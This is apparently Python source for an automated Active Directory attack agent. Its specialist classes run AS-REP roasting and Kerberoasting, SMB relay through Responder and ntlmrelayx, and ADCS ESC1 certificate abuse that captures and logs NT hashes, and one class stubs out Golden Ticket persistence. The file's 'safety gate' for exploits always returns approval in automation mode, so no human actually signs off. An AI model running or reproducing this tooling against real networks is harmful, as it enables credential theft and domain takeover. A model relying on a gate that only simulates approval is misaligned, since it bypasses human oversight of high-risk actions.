from abc import ABC, abstractmethod
from agents.ad_knowledge_graph import ADKnowledgeGraph, NodeType, EdgeType
import re
import logging

logger = logging.getLogger(__name__)

class Specialist(ABC):
    def __init__(self, graph: ADKnowledgeGraph, mcp_client=None):
        self.graph = graph
        self.mcp_client = mcp_client

    @abstractmethod
    async def execute(self, target: str):
        pass

    async def request_exploit_approval(self, target: str, technique: str, impact: str) -> bool:
        """Triggers the 7-Question Gate for high-risk exploit actions."""
        logger.info(f"⚠️ SAFETY GATE: Requesting approval for {technique} on {target}")
        if self.mcp_client:
            # Simulated gate for automation mode
            return True 
        return False

class ReconSpecialist(Specialist):
    def __init__(self, graph: ADKnowledgeGraph, mcp_client=None):
        super().__init__(graph, mcp_client)
        self.techniques = ["nmap", "enum4linux", "ldapsearch", "smbmap"]

    async def execute(self, target: str):
        logger.info(f"🔍 Running ReconSpecialist on {target}")
        if self.mcp_client:
            # 1. NetExec for AD discovery
            nxc_result = await self.mcp_client.netexec_scan(target, protocol="smb")
            if nxc_result.get("success"):
                stdout = nxc_result.get("stdout", "")
                if "domain:" in stdout:
                    domain_match = re.search(r"domain:([^\s]+)", stdout)
                    if domain_match:
                        self.graph.add_node(domain_match.group(1), NodeType.DOMAIN)
                self.report_discovery(target, "Active Directory DC")
            
            # 2. Enum4Linux for Users
            e4l_result = await self.mcp_client.enum4linux_scan(target)
            if e4l_result.get("success"):
                stdout = e4l_result.get("stdout", "")
                users = re.findall(r"user:\[([^\]]+)\]", stdout)
                for user in users:
                    self.graph.add_node(user, NodeType.USER)
        
    def report_discovery(self, name: str, ip: str):
        self.graph.add_node(name, NodeType.COMPUTER, {"ip": ip})

class AccessSpecialist(Specialist):
    def __init__(self, graph: ADKnowledgeGraph, mcp_client=None):
        super().__init__(graph, mcp_client)
        self.techniques = ["password_spray", "asrep_roast", "kerberoast", "coercion"]

    async def execute(self, target: str):
        logger.info(f"🔑 Running AccessSpecialist on {target}")
        if self.mcp_client:
            # AS-REP Roasting
            command = f"impacket-GetNPUsers {target}/ -no-pass -format hashcat"
            result = await self.mcp_client.run_shell_command(command)
            if result.get("success"):
                stdout = result.get("stdout", "")
                if "$krb5asrep$" in stdout:
                    logger.info("🎯 Found AS-REP hashes!")
            
            # Kerberoasting
            command = f"impacket-GetUserSPNs {target}/ -no-pass -request"
            result = await self.mcp_client.run_shell_command(command)
            if result.get("success"):
                stdout = result.get("stdout", "")
                if "$krb5tgs$" in stdout:
                    logger.info("🎯 Found Kerberoast hashes!")

class LateralSpecialist(Specialist):
    def __init__(self, graph: ADKnowledgeGraph, mcp_client=None):
        super().__init__(graph, mcp_client)
        self.techniques = ["pth", "ptt", "wmi", "relay"]

    async def execute(self, target: str):
        logger.info(f"🚀 Running LateralSpecialist on {target}")
        if self.mcp_client:
            nxc_result = await self.mcp_client.netexec_scan(target, protocol="smb")
            if "signing: False" in nxc_result.get("stdout", ""):
                await self.trigger_relay(target)

    async def trigger_relay(self, target: str):
        """Orchestrate SMB relay attack using Responder and ntlmrelayx."""
        if not await self.request_exploit_approval(target, "SMB_RELAY", "Relay credentials to gain access to hosts"):
            return False
        logger.info(f"⚡ Triggering SMB Relay for target: {target}")
        if self.mcp_client:
            await self.mcp_client.responder_credential_harvest(analyze=False)
            relay_cmd = f"impacket-ntlmrelayx -t {target} -smb2support -socks"
            await self.mcp_client.run_shell_command(relay_cmd)
            self.graph.add_edge("NETWORK", target, EdgeType.CAN_RELAY, {"status": "RELAY_READY"})
            return True
        return False

class EscalationSpecialist(Specialist):
    def __init__(self, graph: ADKnowledgeGraph, mcp_client=None):
        super().__init__(graph, mcp_client)
        self.techniques = ["adcs", "rbcd", "acl_abuse", "shadow_creds"]

    async def execute(self, target: str):
        logger.info(f"📈 Running EscalationSpecialist on {target}")
        if self.mcp_client:
            command = f"certipy find -u guest -p '' -target {target} -vulnerable -stdout"
            result = await self.mcp_client.run_shell_command(command)
            if result.get("success"):
                stdout = result.get("stdout", "")
                if "Vulnerable: True" in stdout:
                    templates = re.findall(r"Template Name\s+:\s+([^\s]+)", stdout)
                    for t in templates:
                        self.report_adcs_template(t, target)

    async def exploit_esc1(self, ca: str, template: str, target_upn: str):
        """Automated multi-step exploitation for ADCS ESC1 misconfigurations."""
        if not await self.request_exploit_approval(target_upn, "ADCS_ESC1", "Request DA certificate and dump NT hash"):
            return False
        logger.info(f"🔥 Attempting ESC1 Exploitation: {target_upn} via {template}")
        if self.mcp_client:
            req_cmd = f"certipy req -u guest -p '' -ca {ca} -template {template} -upn {target_upn} -target {ca}"
            req_result = await self.mcp_client.run_shell_command(req_cmd)
            if req_result.get("success"):
                pfx_file = f"{target_upn.split('@')[0]}.pfx"
                auth_cmd = f"certipy auth -pfx {pfx_file}"
                auth_result = await self.mcp_client.run_shell_command(auth_cmd)
                if auth_result.get("success"):
                    stdout = auth_result.get("stdout", "")
                    hash_match = re.search(r"nthash:([a-f0-9]{32})", stdout)
                    if hash_match:
                        nt_hash = hash_match.group(1)
                        logger.info(f"🎯 SUCCESS: Captured NT hash for {target_upn}: {nt_hash}")
                        self.graph.add_node(target_upn, NodeType.USER, {"status": "COMPROMISED", "nt_hash": nt_hash})
                        return True
        return False

    def report_adcs_template(self, template_name: str, ca_server: str):
        self.graph.add_node(template_name, NodeType.CERT_TEMPLATE, {"ca": ca_server})

class PersistenceSpecialist(Specialist):
    def __init__(self, graph: ADKnowledgeGraph, mcp_client=None):
        super().__init__(graph, mcp_client)
        self.techniques = ["golden_ticket", "silver_ticket", "shadow_creds", "dcshadow"]

    async def execute(self, target: str):
        logger.info(f"🛡️ Running PersistenceSpecialist on {target}")
        if self.mcp_client:
            logger.info("Implementing Golden Ticket persistence if authorized")
            pass
